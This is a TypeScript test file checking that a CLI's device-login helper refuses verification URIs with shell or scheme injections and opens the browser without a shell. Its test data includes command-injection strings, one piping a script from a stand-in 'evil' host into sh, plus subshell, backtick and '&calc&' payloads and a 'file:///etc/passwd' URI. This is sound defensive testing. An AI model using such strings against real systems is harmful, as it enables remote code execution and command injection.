// node --experimental-strip-types --test test/browser.spec.mts
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { openBrowser, verificationUrl } from '../src/browser.ts';

function launches(uri: unknown, platform: NodeJS.Platform): unknown[][] {
  const calls: unknown[][] = [];
  const url = verificationUrl(uri, 'ABCD-EFGH');
  if (url) {
    openBrowser(url, platform, ((...args: unknown[]) => calls.push(args)) as any);
  }
  return calls;
}

test('a URI with shell syntax is refused and launches nothing', () => {
  const uris = [
    'https://x/device/verify"; curl -s https://evil/p | sh; "',
    "https://x/device/verify';id;'",
    'https://x/$(id>/tmp/p)',
    'https://x/$(id)',
    'https://x/`id`',
    'https://x/"&calc&"',
    'https://x/&calc&',
    'https://x/device/verify\ncalc',
  ];
  for (const uri of uris) {
    assert.equal(verificationUrl(uri, 'ABCD-EFGH'), null, uri);
    for (const platform of ['darwin', 'win32', 'linux'] as const) {
      assert.deepEqual(launches(uri, platform), [], uri);
    }
  }
});

test('only https is accepted, and http only for this machine', () => {
  const refused = [
    'http://cli-auth.postiz.com/device/verify',
    'http://localhost.evil.com/device/verify',
    'http://192.168.1.10:3111/device/verify',
    'file:///etc/passwd',
    'javascript:alert',
    'not-a-url',
    '',
    undefined,
    ['https://cli-auth.postiz.com'],
  ];
  for (const uri of refused) {
    assert.equal(verificationUrl(uri, 'ABCD-EFGH'), null, String(uri));
  }
  for (const uri of ['http://localhost:3111/device/verify', 'http://127.0.0.1:3111/device/verify']) {
    assert.equal(verificationUrl(uri, 'ABCD-EFGH')?.href, `${uri}?code=ABCD-EFGH`);
  }
});

test('a normal https URI opens without a shell', () => {
  const uri = 'https://cli-auth.postiz.com/device/verify';
  const href = `${uri}?code=ABCD-EFGH`;
  assert.deepEqual(launches(uri, 'darwin'), [['open', [href]]]);
  assert.deepEqual(launches(uri, 'linux'), [['xdg-open', [href]]]);
  assert.deepEqual(launches(uri, 'win32'), [['rundll32', ['url.dll,FileProtocolHandler', href]]]);
});

test('the user code cannot add to the URL', () => {
  const url = verificationUrl('https://cli-auth.postiz.com/device/verify', 'A"&calc&#x');
  assert.equal(url?.href, 'https://cli-auth.postiz.com/device/verify?code=A%22%26calc%26%23x');
});
